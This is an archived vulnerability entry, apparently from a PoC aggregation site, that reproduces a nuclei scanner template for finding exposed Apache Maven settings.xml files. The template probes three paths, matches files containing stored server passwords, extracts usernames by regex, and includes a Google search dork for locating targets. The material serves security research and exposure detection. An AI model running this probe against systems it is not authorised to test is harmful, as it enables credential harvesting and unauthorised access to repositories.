---
title: 'maven-settings-xml-exposure: Apache Maven settings.xml Credentials - Exposure'
cve: ''
severity: 高危
type: ''
vendor: apache
product: ''
published: '2026-09-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/maven-settings-xml-exposure.yaml
biupoc_url: https://poc.biu.life/ti/7P9iBd69xlFiX_jR4Zi19HlQI_iRE1MVoJ1ZJ8FW8IEIpVHOZ9LMGLxnQLry8gCcHTFseMMCUkxFQYVccxUKBqD-Roe0C7Y2jHw21wHURa7gpIRI2FCj
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/maven-settings-xml-exposure.yaml
---

# maven-settings-xml-exposure: Apache Maven settings.xml Credentials - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7P9iBd69xlFiX_jR4Zi19HlQI_iRE1MVoJ1ZJ8FW8IEIpVHOZ9LMGLxnQLry8gCcHTFseMMCUkxFQYVccxUKBqD-Roe0C7Y2jHw21wHURa7gpIRI2FCj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **收录日期**：2026-09-01
- **PoC 状态**：Public

## 描述

Detected An Apache Maven settings.xml file is exposed. The server section of this file stores the credentials Maven uses to authenticate to remote repositories and distribution servers, so a public copy can leak repository usernames and passwords.

## PoC

```yaml
id: maven-settings-xml-exposure

info:
  name: Apache Maven settings.xml Credentials - Exposure
  author: ChrisJr404
  severity: high
  description: |
    Detected An Apache Maven settings.xml file is exposed. The server section of this file stores the credentials Maven uses to authenticate to remote repositories and distribution servers, so a public copy can leak repository usernames and passwords.
  reference:
    - https://maven.apache.org/settings.html
    - https://maven.apache.org/guides/mini/guide-encryption.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-522
  metadata:
    verified: false
    max-request: 3
    google-query: intitle:"index of" "settings.xml" "maven.apache.org/SETTINGS"
  tags: exposure,config,maven,java,credentials,files

http:
  - method: GET
    path:
      - "{{BaseURL}}/settings.xml"
      - "{{BaseURL}}/.m2/settings.xml"
      - "{{BaseURL}}/conf/settings.xml"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "maven.apache.org/SETTINGS", "<server>", "<password>")'
          - '!contains_any(tolower(body), "<html", "<!doctype", "<script", "<meta", "application/json", "application/javascript", "image/", "mongodb over http")'
        condition: and

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '<username>([^<]+)</username>'
# digest: 4a0a00473045022100bbc7497b055a578ec65c180c0417ff57db4b5e3f4214086e36000d9dbb59b7be0220145bf53467a270fb356292acaffc0d0f1c1bb6f7befdd5091cbf0697bdc968e4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_maven-settings-xml-exposure-apache-maven-settings-xml-credentials-exposure.yaml`](../../pocs/2026/2026_maven-settings-xml-exposure-apache-maven-settings-xml-credentials-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/maven-settings-xml-exposure.yaml
